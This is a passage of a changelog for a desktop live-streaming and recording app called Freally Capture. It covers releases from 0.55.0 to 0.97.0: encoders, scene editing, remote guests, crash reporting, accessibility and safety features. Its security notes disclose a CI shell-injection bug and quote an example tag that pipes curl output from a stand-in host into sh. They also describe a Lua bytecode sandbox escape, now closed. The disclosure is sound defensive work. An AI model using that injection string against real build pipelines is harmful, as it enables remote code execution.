  mid-recording (driver reset, GPU contention), the session hot-swaps down a ladder — the other
  hardware family, then x264 — instead of dying. The stream rides its existing reconnect; the
  recording continues in a new file; an honest toast + a sticky stats-dock note say exactly what
  happened. Network faults never trigger a swap.
- **Broadcast safety alarms** (CAP-M10). Always-on watchdogs while output runs: **silent program
  audio**, **sustained clipping**, a **black or frozen program picture** (classic CV — sampled luma
  + frame delta over the existing readback, no ML), and a **low-disk forecast** ("~22 min left at
  the current bitrate"). Non-modal: a dismissible banner + the screen-reader announcer.
- **A panic button** (CAP-M22). One global hotkey cuts program (and the vertical canvas, and any
  projectors) to a configurable privacy slate, stops every capture, and hard-mutes all audio — the
  microphone isn't even being captured — while the stream and recording stay up. Restoring is a
  deliberate two-step confirm.
- **A redacted diagnostics bundle** (CAP-M24). "Export diagnostics" writes a zip (config snapshot,
  encoder/device probe, recent stats, the last crash report) built by a strict **allowlist** —
  stream keys, passwords, tokens, file paths and user text are never read, let alone included. You
  can read the exact content before exporting; nothing is ever sent anywhere.
- **A go-live pre-flight checklist** (CAP-M09). Go Live now runs the checks first: targets keyed,
  encoder usable, sources healthy, disk space sufficient — each green/red with a one-click fix —
  plus honest nudges for mic/desktop-audio metering and the replay buffer. An optional setting
  holds Go Live until every blocking check is green.

### Changed
- mp4/mov recordings switched from write-index-at-the-end (`+faststart`) to fragmented writing;
  the salvage repair (or Remux) produces a classic faststart file when an editor insists on one.
- The `HotkeySettings` validator now bounds the still-grab and panic accelerators too.

## [0.97.0] — 2026-07-11 (Scene authoring & monitoring — CAP-M Batch 1)

> The first of the three must-have batches on the road to 1.0.0. The compositor learns to be *edited*
> like a studio, not just driven: an undo history behind every scene edit, a multi-select with
> align-and-distribute and pull-out guides, precise transforms you can copy between items, and a
> keying workbench that shows you the matte. And it learns to be *watched*: a multiview of every
> scene, fullscreen projectors for any scene / source / program / preview on any display, and a
> one-key lossless still grab. Finally, it opens up to the world it came from — importing an OBS
> scene collection, and finding the media that moved.

### Added
- **Multi-step undo/redo for every scene edit** (CAP-M01). A bounded, labelled snapshot history rides
  under the same lock as the collection; a continuous gesture (a drag, a fader ride) folds into one
  step; `Ctrl`/`Cmd`+`Z` reverses edits — never the live show (selecting the program scene, center
  view, and focus stay off the stack). A viewable history list shows exactly what each step will undo.
- **An OBS scene-collection importer** (CAP-M02). Point it at an OBS `scenes.json` and it maps the
  scenes, z-order, per-item visibility/lock/blend, colour/text/image/media sources, display/window/
  camera/audio captures, nested scenes, and the video **and** audio filters it recognizes — then hands
  back an **honest per-source report**: what came across clean, what needs its capture device re-picked,
  what references a file to check, and what had no equivalent and was skipped. Item sizes and positions
  are fitted from OBS's layout (a scene file carries neither native source sizes nor the canvas), so the
  report says so.
- **A missing-file doctor** (CAP-M03). On load — or on demand from the palette — it scans the collection
  for image / media / font / LUT / mask paths that no longer resolve and offers to relink each. Fixing
  one broken path repairs every scene that used it; "Locate in folder…" bulk-matches by name.
- **Alignment gets a full multi-select** (CAP-M04). Shift-click and a rubber-band marquee select many
  items; drag any of them to move the group (snapped as one box); align their edges/centers to each
  other or distribute them evenly. And you can pull out your own **guide lines** — drag to move, drag
  off-canvas to delete — that dragged items snap to, drawn over both the JPEG and the native GPU preview.
- **A precision transform panel with copy/paste** (CAP-M05). Type an item's anchor-relative position,
  size, rotation and crop; copy a transform or a whole filter chain and paste it onto another item as a
  single undo step.
- **A keying workbench** (CAP-M26). Tune a chroma/colour/luma key against a live single-source view with
  a matte mode (alpha → grey), an eyedropper, a loupe, and a draggable before/after split.
- **A multiview monitor** (CAP-M06) — a live grid of every scene with red (program) / green (preview)
  tally, click to cut or (in Studio Mode) stage. It can open as its own window on any display.
- **Projectors for anything, anywhere** (CAP-M07) — fullscreen the program, the Studio-Mode preview, a
  **specific scene**, or a **single source** on any connected display (or a floating window). Projectors
  reopen where you left them next launch.
- **A one-key still grab** (CAP-M08) — a lossless PNG of the program (or a single source, pre/post
  filter) into the recordings folder, bindable to a global hotkey.

### Changed
- Scene selection is now a first-class multi-selection throughout the preview; a batch transform commits
  align / distribute / group moves as a single undo step.
- The `preview://` pipe grew per-target full-res projector slots and per-scene projector routing
  alongside the existing program / preview / vertical / workbench / multiview slots; CORS stays pinned to
  the app's own origins.

## [0.96.0] — 2026-07-10 (Accessibility, 18 languages, onboarding & themes)

> Phase 9: the launch polish. The studio now speaks eighteen languages, is fully operable from the
> keyboard and audible to a screen reader, configures itself on first run, and can be themed light.
>
> Two of the bugs below would have shipped in 1.0.0 and are worth naming, because both were invisible
> in review and both are now enforced by a lint or a test rather than by memory. The light theme was
> only half-repaired — dark mode looks perfect whether or not a surface has a light override, so
> white-on-white controls pass code review every time. And upgrading from 0.95.1 would have re-run
> the first-run wizard, whose starter template drops a second display capture onto the scene an
> existing user had already arranged.

### Added
- **The studio speaks 18 languages** (TASK-902) — `ar de en es fr hi id it ja ko nl pl pt-BR ru tr uk
  vi zh-CN`, from a Fluent catalog of **989 keys**. A fresh install follows the operating system's
  language; an explicit choice wins. Arabic drives `<html dir="rtl">`. English is layered beneath
  every locale, so a key a translator has not reached renders in English rather than as a raw id.
  `npm run i18n:lint` fails CI on a missing key, an orphaned key, a duplicate, or a `t("…")` that
  names nothing.

  A parity lint proves the 18 catalogs agree *with each other*; it says nothing about whether the
  app's strings are in them. Three further gates close that gap: a test that every entry of a label
  table resolves, a scan for keys nothing references, and a scan for `t()` called at module scope —
  which would freeze a string to whatever language was loaded at import and never re-translate it.

- **A first-run wizard that configures the machine it is actually running on** (TASK-903, TASK-905).
  It enumerates the GPUs and physical cores, ranks the available hardware encoders, and proposes an
  encoder, canvas, fps and bitrate *with the reason stated in the user's language*. An encoder the
  driver has already refused is skipped rather than recommended. Accepting is one click; so is
  keeping your settings. Skipping counts as finishing — the wizard never returns.

- **A command palette** on `Ctrl`/`Cmd`+`K` (TASK-904), matching on subsequences, so `ssc` finds
  "Start Screen Capture".

- **One Settings modal and an About page** (TASK-906, TASK-907) — language, theme, and the stats dock
  in one place; version, build metadata, licences and the bug reporter in the other.

- **Light and custom themes.** The accent colour is a CSS custom property validated as `#rrggbb` on
  both sides of the IPC boundary, because a string written into a stylesheet is an injection sink.

- **The studio is now navigable without a mouse or a monitor** (TASK-901). Every keyboard stop draws
  a visible focus ring; dialogs trap `Tab` and hand focus back where they took it; `aria-modal` is
  now backed by a real trap rather than a promise. Going live, recording, reconnecting, and losing a
  second of video to dropped frames are announced to screen readers through an `aria-live` region.
  The OS "reduce motion" setting is honoured.

### Fixed
- **Upgrading no longer re-runs the first-run wizard.** `completedOnboarding` is new, and a missing
  key defaults to `false`, so every existing install would have been greeted by a wizard whose
  starter template adds a *second* display capture on top of the scene the user had already arranged.
  Settings files are now migrated on load: one that predates the field but has already accepted an
  EULA has plainly been run before. Keyed on the field being *absent*, not falsy — someone who quits
  halfway through the wizard wrote `false` on purpose and must see it again.

- **The light theme no longer renders white-on-white.** Panels are drawn with translucent *white*
  over near-black, and a CSS variable cannot reach inside a `bg-white/10` utility class, so the light
  theme re-tints those class names with translucent black. Six were missed: the mixer mute/gate
  chips, the REC badge, download progress-bar tracks, status chips, the stats-dock "ended" dot, and
  the EULA blockquote rule. `npm run theme:lint` now fails CI on any white-alpha utility that has no
  light override and no allow-list entry saying why it may stay white.

- **Choosing an accent colour no longer throws a light-theme user into the dark.** The swatch forced
  the theme to Custom so that it "worked" from any mode, but Custom is dark-based — one nudge of the
  colour silently discarded Light. The swatch is disabled outside Custom instead.

- **Screen readers no longer announce a frame-drop burst on every reconnect.** The dropped-frame
  count is cumulative and keeps climbing through an outage, so the first status tick back on air
  compared against the pre-outage baseline and announced the whole outage as a fresh burst — on top
  of the "reconnecting" and "live" announcements the listener had already heard.

- **A failed settings save no longer discards an unrelated setting.** The rollback restored the whole
  settings snapshot captured when the dialog rendered, so a save that failed could undo a *different*
  setting that had succeeded in the meantime. The store is re-read instead.

- **`.frec` recordings now carry their own Explorer icon.** Tauri's `fileAssociations` schema has no
  `icon` field and its NSIS template hardcodes the association's `DefaultIcon` to the app executable,
  so every recording showed the studio's icon while `icons/frec.ico` sat unused in the install
  directory. A `NSIS_HOOK_POSTINSTALL` hook rewrites the ProgId's `DefaultIcon` after the association
  is written, and signals `SHCNE_ASSOCCHANGED` so Explorer repaints without a sign-out. *(Windows;
  the macOS `.icns` and the MSI bundle still show the app icon — separate follow-ons.)* Note the
  association is registered by the **installer**, so a `.frec` shows the generic icon until Freally
  Capture is installed rather than run from a build directory.

## [0.95.1] — 2026-07-09 (Crash reporting, EULA persistence & dialog fixes)

> Six bugs found while drilling the bug-report flow on real hardware — two of which would have shipped
> in 1.0.0 — plus the crash-reporting and updater work those drills demanded. A crash now tells you it
> happened and brings the studio back with the report already open.

### Fixed
- **A crash now tells you it happened, and brings the studio back.** A dying app cannot show its own
  error window, so the panic hook spawns the same executable as a tiny Tauri-free helper
  (`--crash-notice <pid>`), which shows a native "Freally Capture stopped unexpectedly" dialog, waits
  for the crashed process to leave the process table, and relaunches. The reopened studio surfaces
  the scrubbed report automatically. The wait is load-bearing: relaunching while the corpse still
  holds the single-instance lock folds the new launch into the dying app and leaves no studio at all.
- **Accepting the EULA no longer un-accepts itself.** `App.tsx` reads settings *and* the EULA status
  at mount, so the settings snapshot predates acceptance; changing any setting in that same session
  wrote the stale `acceptedEulaVersion: null` back over it and the gate returned on the next launch.
  A profile saved before acceptance did the same. `SettingsStore::set()` now preserves the field and
  `accept_eula()` is its only writer.
- **Dialogs were trapped inside their dock.** `Panel`'s `backdrop-blur` makes it the containing block
  for `position: fixed`, so `PickerShell`'s overlay centred itself inside the dock's box rather than
  the window — 16 of 19 dialogs, including *Check for updates*, rendered partly off-screen with their
  buttons unreachable. `PickerShell` now portals to `document.body`.
- **Emailed crash reports silently opened nothing.** URL length was bounded by character count, but
  percent-encoding inflates a 3-byte character ninefold — a real backtrace produced a ~7800-character
  `mailto:`, past the ~2048 Windows ShellExecute limit, which opens a blank window and reports no
  error. The bound is now on the **whole URL** (scheme, address, subject and body together), enforced
  on encoded length, and truncation never splits an escape. Bounding only the body was not enough:
  a subject is user text, and 80 CJK characters encode to 720 bytes, so a non-English report still
  reached ~2285 characters.
- **Two simultaneous panics showed two crash dialogs.** `panic = "abort"` does not stop the world
  instantly, so two threads could each run the hook. The notice now spawns at most once per process.
- **A crash-notice helper with no readable pid relaunched immediately**, straight into the
  single-instance race it exists to avoid. It now waits a fixed interval instead.
- **Dropdown menus stayed open when you clicked away.** The Sources rail's **+** menu and both
  *Add filter* menus now close on an outside click or Escape. Escape closes the innermost thing only,
  so a menu inside a dialog takes one press to dismiss and a second to close the dialog.

### Added
- **Compose in Gmail** alongside the existing mail-client button — plain https, no API key, nothing
  auto-sent; a signed-out user meets Google's login screen and returns to the pre-filled draft.
- **Crash reports carry the time they happened**, in the user's local clock with its UTC offset and in
  UTC. The offset is weakly identifying and is documented as the one deliberate exception to the
  report's "no personal identifiers" rule; the user reads the exact text before sending.
- **The studio checks for updates once at launch** and surfaces the new version, its number, and this
  file's release notes in a read-only field, with an explicit yes/no. A pending crash report always
  wins the dialog slot; the update waits for the next launch. Offline or rate-limited checks stay
  silent. `latest.json` now carries the version's `CHANGELOG.md` section as its `notes`.
- Windows updates now run the NSIS wizard (`installMode: basicUi`) so the Finish page offers **Run
  Freally Capture** and a desktop-shortcut checkbox, instead of restarting silently. The installer
  also carries the app icon (`nsis.installerIcon`) rather than NSIS's stock one.

### Removed
- The **Testing** section of the bug-report dialog (*Simulate a crash report*, *Force a test crash*)
  and its two IPC commands. A "crash the app" control has no business shipping in a live studio; the
  loop is drilled with the `--test-crash` launch flag, which has no button and no command behind it.

### Security
- **Release workflow: shell injection via the tag name.** `${{ github.ref_name }}` was interpolated
  straight into `run:` blocks, so GitHub spliced the tag into the shell *source* before bash parsed
  it. Ref names forbid spaces but allow `"`, `;`, `$` and backticks, and `${IFS}` supplies the space —
  a tag like `v1";curl${IFS}evil|sh;"` would execute. The tag now reaches the script through `env:`,
  as data. Exploiting it required tag-push access, so this is defence in depth.
- The release job's `actions/checkout` now sets `persist-credentials: false`. It holds
  `contents: write` and only reads `CHANGELOG.md`; leaving the `GITHUB_TOKEN` in `.git/config` would
  have handed any future injection a ready path to push.
- `PRIVACY.md` now states plainly that the update check runs **once per launch** rather than only on
  request, and that it sends nothing about the user — the previous wording said every network request
  was "initiated by your action," which the new startup check made untrue.

## [0.95.0] — 2026-07-08 (Game capture, distribution & per-app audio — Phase 8)

> Signed self-hosted auto-update, per-application audio capture, an NDI runtime seam, a game-capture
> seam that flags the anti-cheat risk honestly, a first-run EULA gate, and video-in-stream for
> reaction/critique — the Phase 8 "toward 1.0.0" surface, all local and off by default.

### Added — Phase 8
- **Signed self-hosted auto-updater** (TASK-803) — the app checks a signed `latest.json` on the
  GitHub releases endpoint and verifies every download against a minisign public key baked into the
  binary before applying it (an unsigned/tampered package is refused). **⭳ Check for updates…** in
  the Controls dock — nothing downloads without a click; the app restarts to finish. The release
  pipeline signs each artifact and composes `latest.json`; macOS Developer-ID + notarization is
  wired and gated on secrets (paid-cert upgrade, no workflow change). See `design/updater-signing.md`.
- **Per-application audio capture** (TASK-805) — capture one app's audio as its own mixer source.
  Windows-first via WASAPI **process loopback** (`ActivateAudioInterfaceAsync` on the process-loopback
  virtual device, Win10 2004+); the COM `unsafe` is isolated in the new `fcap-appaudio` crate so
  `fcap-audio` stays `#![forbid(unsafe_code)]`. It gets a full mixer strip (VU, fader, mute,
  monitoring, filters, track). Linux/macOS show the honest per-OS guidance. Sources ▸ **Application
  Audio**.
- **Game Capture seam + honest anti-cheat/AV flagging** (TASK-801) — "Game Capture" (injecting a
  DX/GL/Vulkan hook) is an opt-in, **flagged milestone**: the app never injects silently and surfaces
  the anti-cheat **ban risk** + AV risk before any hook. The working path today — **Window Capture**
  (borderless/windowed) — is recommended per-OS (Wayland → the portal). Sources ▸ **Game Capture
  (read first)**.
- **NDI runtime seam** (TASK-804) — optional NDI output detects a user-installed NDI runtime (never
  bundled) via the documented env vars + default dirs and link-probes it; the typed output flag is
  gated on that detection. Frame-send binds to the free NDI SDK headers (named follow-on). Surfaced
  read-only in Components ▸ **Optional integrations**.
- **First-run EULA acceptance gate** — the studio doesn't render until the current EULA version is
  accepted (scroll-to-read **I Agree** / **Decline & Quit**); acceptance is persisted and re-prompts
  only when the EULA version changes. `EULA.md` is embedded at build time so the accepted text is
  exactly what ships.
- **Video in the stream (reaction/critique)** — embed a video into the scene and **pause/resume it
  live** while talking over it, then remove it — the Media source's audio pauses and resumes in the
  mix with the picture (⏸/▶ on media sources).
- **In-app component downloads** — the on-demand ffmpeg download now shows an explicit
  `98.35%`-style percentage beside its progress bar + cancel. A new **Browser Source runtime
  (Chromium/CEF)** component downloads the ~100 MB CEF runtime the same honest way: it resolves the
  newest stable build from the official CEF build index, **verifies the download against that
  index's SHA-1 before unpacking** (no bundling, no hardcoded hash), and caches it per-user — with
  the same %/bar/cancel UI. The browser *source* that renders through the runtime is its own
  follow-on milestone; this ships the runtime download.

### Scoped honestly (Phase 8)
- **VST2/3** (TASK-804) — deferred behind a flag: the VST2 SDK is no longer licensed by Steinberg and
  VST3 is GPLv3-or-proprietary, both conflicting with a $0/no-extra-license build. The owned DSP
  filter set (denoise, gate, compressor, limiter, EQ, gain, ducking) is the shipped alternative.
- **Game-capture GPU-hook injection** and **NDI frame-send** are the named follow-on milestones the
  seams above are stable for.

## [0.90.0] — 2026-07-08 (Remote control, scripting & plugins — the extensibility surface)

> Drive the studio from a Stream Deck, react to go-live with a script, embed a chat dock, and extend
> the app with a plugin — the Phase 7 extensibility surface, all **local and off by default**.

### Added — extensibility (Phase 7)
- **WebSocket remote-control API** (TASK-701) — a password-protected WebSocket a Stream Deck /
  Companion-style controller connects to: switch scenes, run the transition, start/stop the stream
  and recording, save replays, set mutes/volumes — the same actions as the UI, nothing more (it
  cannot read files). **Off by default**; binds `127.0.0.1` unless LAN is explicitly enabled;
  disabled means the port is closed. Auth is challenge–response — the password never crosses the
  wire. Settings → Controls → **⌁ Remote…**.
- **Browser docks** (TASK-702) — open a chat popout, alerts page, or Companion web buttons as their
  own window beside the studio (http/https only; the dock has no access to the app, it just
  renders). Controls → **⧉ Docks…**.
- **Sandbox Lua scripting** (TASK-703) — `.lua` scripts that react to studio events (go-live, scene
  change, recording state) and drive the same command surface as the remote API. The sandbox has
  **no file or OS access** (no `io`/`os`/`require`, and the bytecode loaders are closed); a script
  error is contained. `scripts/sample.lua` shows the API. Controls → **⚡ Scripts…**.
- **Plugin SDK** (TASK-704) — documented `Source`/`Filter` contracts + a registry seam, so a plugin
  crate can add a source or filter **without touching core**. `plugins/checkerboard` is the complete
  sample; `design/plugin-sdk.md` is the guide.
- **Web join page for phone guests** (TASK-R3) — the invite QR now opens
  `docs/join.html` on the Pages site: the guest end of a remote-guests session running in a plain
  browser (camera + mic, explicit-click join, self-mute under the two-gate model, host talkback +
  host-view, screen share where the browser supports it, auto-rejoin with backoff) — no install,
  no CDN (PeerJS vendored). The copyable `freally://` link still opens the app directly.

### Fixed
- **Native preview (Windows)** — the render thread's first surface build is now serialized with
  UI-thread DirectComposition commits under the overlay lock (a narrow blank-preview race when a
  resize landed exactly as the surface was born), and the native selection box now reuses the
  compositor's own crop chain-size fold instead of a hand-rolled copy (TASK-NP7).
- **Window capture** — the cursor pump no longer synthesizes undrawn ~60 fps frames while the
  cursor moves somewhere that is *not* over the captured window (another window occluding it, or
  anywhere else on the desktop). Found by the new process-per-test live harness
  (`scripts/live-capture-tests.ps1`, TASK-NP9), which also sidesteps the WinRT/D3D teardown race
  that could crash multi-test live runs.
- **Charter docs** — README / PRIVACY / SECURITY now describe the opt-in remote-guests P2P
  network surface honestly (expiring invites, explicit-click join, P2P DTLS-SRTP media, the
  broker carries only the handshake, optional user-owned TURN, moderation + ban semantics), and
  `THIRD-PARTY-NOTICES.md` gained the missing PeerJS + qrcode-generator entries.

### Security
- **Lua sandbox hardening** — the scripting sandbox now closes the base-library `load`/`loadstring`
  and `string.dump`, not just `dofile`/`loadfile`. Lua 5.4's `load` defaults to accepting **binary
  bytecode**, whose loader is unverified — a crafted bytecode chunk is a native-code VM escape that
  would bypass the no-io/no-os sandbox entirely. Caught by this phase's security review before
  release; a regression test asserts all three are gone.

## [0.85.0] — 2026-07-07 (Streaming depth: multistream / SRT / WHIP + scene/source/encoder depth)

> **The magic moment** — go live to Twitch **and** YouTube at once while recording a separate
> local copy and saving a 30-second replay, with a vertical 9:16 output, nested scenes, and a
> live chat overlay that needs **no API key or sign-in, ever**.

### Added — streaming depth
- **Simultaneous multistream** (TASK-601) — go live to several targets at once, **direct to each
  platform** (no restream server). Targets whose encode settings match **share a single hardware
  encode** (fanned out through ffmpeg's `tee`); different settings encode separately. A failed
  target is split out to its own reconnecting lane so it can never drag a healthy one down; the
  stats dock shows independent per-target health + bitrate.
- **SRT and WHIP** (TASK-602) — stream to a self-hosted SRT ingest or a WebRTC WHIP endpoint
  alongside RTMP/RTMPS, with reconnect + health. The installed ffmpeg's SRT/WHIP support is
  probed honestly at Go Live. WHIP stream keys ride the `Authorization` header, never the URL.
- **Rolling replay buffer** (TASK-603) — while armed, a background encode keeps the last N seconds
  as small on-disk segments (bounded memory + disk); a global hotkey saves them to a playable file
  **without interrupting the stream or the recording**, with length + quality presets.
- **Vertical / multi-canvas** (TASK-604) — a second canvas (e.g. 9:16) composed from any scene at
  its own size, **recordable and streamable independently** of the main canvas; a live preview and
  its own fps stat.

### Added — scene / source / filter / encoder depth
- **Nested scenes, source groups, and per-scene audio** (TASK-605) — a scene composed as a source
  inside another (cycle-safe); groups that move/show/hide together; a per-scene mixer override so a
  scene can sound different from the global mix.
- **Transition packs** (TASK-606) — a **stinger** (a video over the cut), a **custom luma-wipe
  image**, and more built-in wipe patterns (horizontal / diamond / clock).
- **Image Slideshow source + capture-card presets** (TASK-607) — an ordered image set cycling on a
  timer with an optional crossfade, loop/hold-last and shuffle; common Elgato/AVerMedia format
  presets in the video-device picker (only modes the card actually advertises).
- **Color-key / luma-key + render-delay filters** (TASK-608) — key out any color by RGB distance
  (non-green backdrops), key on brightness, and delay a source's video by N ms to line it up with
  audio.
- **Encoder depth** (TASK-609) — **Rec.709** color pinned on every wire encode (no more washed/
  shifted HD colors), an optional **output downscale** (record/stream at a different resolution
  than the canvas — per stream target), and high-FPS (120/144/240) + 4K paths. HDR is documented
  honestly as out of scope (the canvas is 8-bit SDR).
- **Recording chapter markers** (TASK-610) — a marker hotkey drops a chapter into the active
  recording (mkv chapters, or a readable sidecar for other containers). Platform-side stream
  markers need account APIs — out by charter, said honestly in-product.
- **Live chat overlay** (TASK-613) — a transparent, time-stamped on-canvas record of the incoming
  livestream chat (username + message + a 12-hour timestamp). **The end user never needs an API
  key, a developer account, or a sign-in for YouTube or Twitch:** YouTube reads through an owned
  InnerTube client exactly like the web player, Twitch reads anonymous IRC, Kick polls its public
  endpoint. A chat flood only ages old lines out — it can never stall the stream, the recording,
  or the overlay.
- **Floating reactions overlay** (TASK-614) — viewer reaction emoji rise and fade **baked into the
  program** (recorded and streamed), from the in-app reaction bar or spotted in the same no-key
  chat ingest; a bounded particle pool means a reaction flood only caps what's on screen.

### Deferred (honest)
- **Virtual-camera depth** (TASK-611) — a real virtual camera is a signed OS driver component (its
  own milestone). The feed model (program / vertical / single source) and the per-OS transport seam
  ship now; the button stays disabled with the whole story in its tooltip.
- **Browser source** (TASK-612) — a design spike (`design/browser-source-spike.md`) recommends a
  CEF-class embed shipped as an on-demand component (like ffmpeg); the decision is Mike's.

## [0.70.0] — 2026-07-06 (Streaming + Studio MVP — first public)

> The studio you can go live with: single-target RTMP/RTMPS streaming, Studio Mode + GPU
> transitions, global hotkeys, profiles + scene collections, a real stats dock — and the full
> P2P **Remote Guests** collaboration merged in from Phase R.

### Added
- **Single-target streaming** (RTMP/RTMPS to Twitch/YouTube/Kick/Facebook/Trovo/Custom) with a
  secret, redacted stream key, reconnect backoff, and auto-record-on-Go-Live; the local recording
  is never touched by stream state.
- **Studio Mode + GPU transitions** — a live preview pane and a commit transition (cut/fade/slide/
  swipe/luma) the audience sees.
- **Global hotkeys** (record / Go Live / transition) and a **real stats dock** (fps / dropped /
  render-ms + this process's CPU% / memory).
- **Profiles + scene collections** — switchable settings + scene snapshots, remembered across
  restarts.
- **Remote Guests (Phase R)** — opt-in P2P/WebRTC remote collaboration: expiring invite links,
  guest mic into the mixer, two-gate mute, Highlight Speaker, the screen-plus-corners layout, and
  a user's own opt-in TURN relay (no author-run infrastructure).

## [0.56.0] — 2026-07-06 (Native GPU preview + Window Capture upgrades)

> The preview now *feels* like OBS on **Windows, macOS, and Linux**: the compositor's GPU output is
> painted straight onto the screen with no read-back/encode round-trip — and Window Capture picks
> with live thumbnails, survives a restart, and recovers on its own.

### Added — native GPU preview ("OBS feel") on Windows, macOS, and Linux
- **A zero-copy native GPU preview surface** that replaces the read-back → JPEG → canvas preview with
  the compositor's own GPU output painted directly on screen — no encode round-trip, no lag. Per OS:
  **Windows** a **DirectComposition** surface (wgpu `SurfaceTargetUnsafe::CompositionVisual` on DX12)
  composited *above* WebView2, **verified real-time on hardware**; **macOS** a **CAMetalLayer** over
  the WKWebView (Metal); **Linux** an X11 child window driving a **Vulkan/GL** surface (Wayland keeps
  the JPEG preview for now). All three are **CI-proven to render** — the screenshot smoke asserts the
  actual pixels on every push. The interactive **selection box + transform handles are drawn into the
  GPU frame itself** (preview-only — never recorded or streamed). Under the hood the GPU stack was
  **upgraded wgpu 0.20 → 27**. The JPEG preview stays as the universal fallback and returns
  automatically whenever the native surface isn't viable (a non-DX12 Windows GPU, Wayland, a lost
  surface).

### Added — a live-thumbnail window picker that lists every window
- **The Window Capture picker now shows a live thumbnail of every open window** — a tile grid of
  real captured frames, refreshed while the picker is open (staggered so opening it doesn't burst
  the backend), with a manual refresh button. Thumbnails travel as **in-memory JPEG `data:` URIs
  over IPC — nothing is ever written to disk**, so they vanish the moment the picker closes.
- **Minimized windows are listed too** (they were previously filtered out): Windows falls back to
  the window's restored size when it's iconic, macOS enumerates off-screen windows, and Linux/X11
  already listed them. A dedicated **window-enumeration CI job** opens two windows, minimizes one,
  and asserts both appear.
- **The yellow Windows capture border is gone** — Windows.Graphics.Capture sessions now request no
  border (best-effort; older Windows builds that don't support it keep the old behavior).

### Added — Window Capture that re-binds on restart + auto-recovery
- **A Window Capture re-attaches to the *same* window when you relaunch the app** — the way OBS Studio
  does. An OS window handle (Windows `HWND`, macOS `CGWindowID`, X11 XID) is only valid for one session,
  so a saved Window source now also stores the window's **durable identity** — its executable / owning
  app, its window class, and its title — and on start **re-resolves the live window by matching that
  identity**, anchored on the app so it never binds to an unrelated program (class + title break ties
  between several windows of the same app). Handle-only ids from older saved scenes still load. *Windows
  is verified on hardware; macOS (ScreenCaptureKit) and Linux/X11 share the same matcher and are
  validated in CI; Wayland is unaffected — its system portal re-picks the source and is already durable.*
- **Errored captures recover on their own.** A Display / Window / Video Capture source that failed
  because its window, monitor, or camera wasn't there yet is **retried automatically** (per-source
  exponential backoff, 3 s doubling to 60 s), so it goes live the moment the window reopens or the
  device reconnects — no manual Retry needed (the Retry button stays for an on-demand nudge).
  Screen-picker portal and media sources are left alone.
- **A captured window that closes mid-session is detected reliably.** Windows' capture-closed event
  never fires for some elevated / tray-hiding apps, which would have left the source frozen "live"
  on its last frame; the capture now also watches the window handle itself and errors out the moment
  the window is really gone — which is exactly what arms the auto-recovery above.
- **The mouse cursor now tracks in Window Capture — focused or not.** Windows only composites the
  cursor into captures of the *focused* window (an unfocused one gets no cursor, and no frames at all
  while its content is static), so a captured app you weren't clicking on looked frozen. Freally
  Capture now **draws the cursor itself**, the way OBS does — real cursor shapes (alpha, classic
  mask, and inverting cursors), tracked live and composited into the frame, with frames synthesized
  when only the cursor moved. Measured on hardware: an unfocused window went from ~0 updates to
  **55 fps under fast movement / 32 fps at hover speed**. **Display capture** got the same treatment:
  the cursor keeps moving in a recording even when the rest of the desktop is static.

## [0.55.0] — 2026-07-03 (Audio mixer + recording)

> The 0.55.0 rung is **Phase 3 (audio mixer + filters)** plus **Phase 4 (recording)** — the studio can
> now mix and **record** its program feed to disk, multi-track, with the best available hardware encoder
> or the owned lossless codec.

### Added — recording (Phase 4)
- **The owned `freally-video` (`.frec`) lossless codec** (`fcap-encode`): the default local-recording
  format, authored here and **owned outright** — temporal frame deltas + PNG-style left-pixel
  prediction + an owned byte-aligned **FLZ** (LZ77) stage, every technique decades-expired or
  public-domain, **zero dependencies, nothing fetched**, `#![forbid(unsafe_code)]`. The container carries
  up to **6 interleaved stereo PCM tracks** with absolute sample positions (A/V sync + gapless pause by
  construction), intra frames on a ~2 s cadence, a seek index, and a **truncation-tolerant reader** (a
  crashed recording plays back to its last complete chunk; corrupt input errors, never panics, and is
  allocation-capped against hostile files). Real-time verified: a synthetic 1080p60 encode holds its
  budget.
- **Encoder detection + the encoder catalog**: a `wgpu` GPU probe (vendor ids + name heuristics,
  software rasterizers skipped) drives per-OS offer rules — **NVENC / Quick Sync / AMF** on Windows,
  **NVENC / VAAPI** (render-node gated) on Linux, **VideoToolbox** on macOS — always alongside the
  universal **x264 / x265 / AV1** CPU fallbacks. Hardware encoders are offered as honest candidates and
  **confirmed by a real 3-frame smoke encode** on first use (support varies by GPU + driver); every wire
  encoder labels its ffmpeg dependency.
- **Multi-track muxing, containers, and file splitting**: record to **mp4 / mkv / mov / webm** (wire
  codecs) or the owned **`.frec`** (lossless), with **up to 6 audio tracks**, and **automatic file
  splitting** into standalone playable segments. The recording engine runs a strict-CFR clock (frame
  count locked to recorded time), so A/V stays in sync through stalls and **pause/resume is gapless
  within one playable file**. The main recording is architected to continue regardless of stream state
  (streaming lands in 0.70.0), and a **separate-track local copy** is persisted for it.
- **The clearly-labeled, on-demand ffmpeg bridge** (`fcap-encode::ffmpeg`): the patent-encumbered wire
  codecs (H.264/AAC/HEVC/AV1) run through ffmpeg, which is **never bundled**. On first use it is fetched
  from a **per-OS pinned build** (URL + **SHA-256 baked into source**, cross-checked against the
  publisher's own checksum), **hash-verified before anything runs** (a mismatch aborts the install),
  extracted (a single member — archive paths are never used for writing), and driven as a **separate
  process** (which also keeps its LGPL/GPL license isolated from the owned app). A clearly-labeled
  **Components** panel shows what it is, why it exists, the pinned source, and live %/of-total/MB/s
  progress; the owned `.frec` path needs none of it.
- **HEVC / AV1 recording + post-record remux**: HEVC and AV1 record through the labeled ffmpeg path
  (hardware where the GPU supports it); a **Recordings** list (Controls → Files…) shows finished files
  newest-first and offers **Remux to MP4** (mkv → mp4, `-c copy`, no re-encode, faststart, `hvc1` tag on
  HEVC). The remux command validates the path lives inside the recordings folder — the webview can never
  point it at arbitrary files.
- **Encoder settings + presets** (Settings → Output): rate control **CBR / VBR / CQP** + bitrate +
  keyframe interval, per-encoder **Quality / Balanced / Performance** presets (mapped onto each family's
  own knob), per-track audio bitrate, and one-click **Lossless / High-quality / Balanced** record
  presets. Recording controls in the dock: **Start / Stop / Pause / Resume**, a pulsing **REC**
  indicator with duration (pauses excluded) + track count, and the last session's files or its honest
  error.
- **The Media source** (`fcap-sources::media`) — folded in from Phase 2: a video/image file composed on
  the canvas **with its audio in the mixer**. Still images decode once (like the Image source); **`.frec`
  plays through the owned codec** with nothing fetched; the wire formats decode through the labeled
  ffmpeg component (`-hwaccel auto` hardware decode, software fallback, loop/restart), and a stop
  watchdog means a wedged decoder can never wedge the studio. Media audio flows through a new
  **media-audio hub** so a media clip gets a full mixer strip (fader, filters, tracks, sync offset) with
  no special cases.

### Added — audio mixer (Phase 3)
- **The owned audio engine** (`fcap-audio`): a `cpal` capture graph running everything internally as
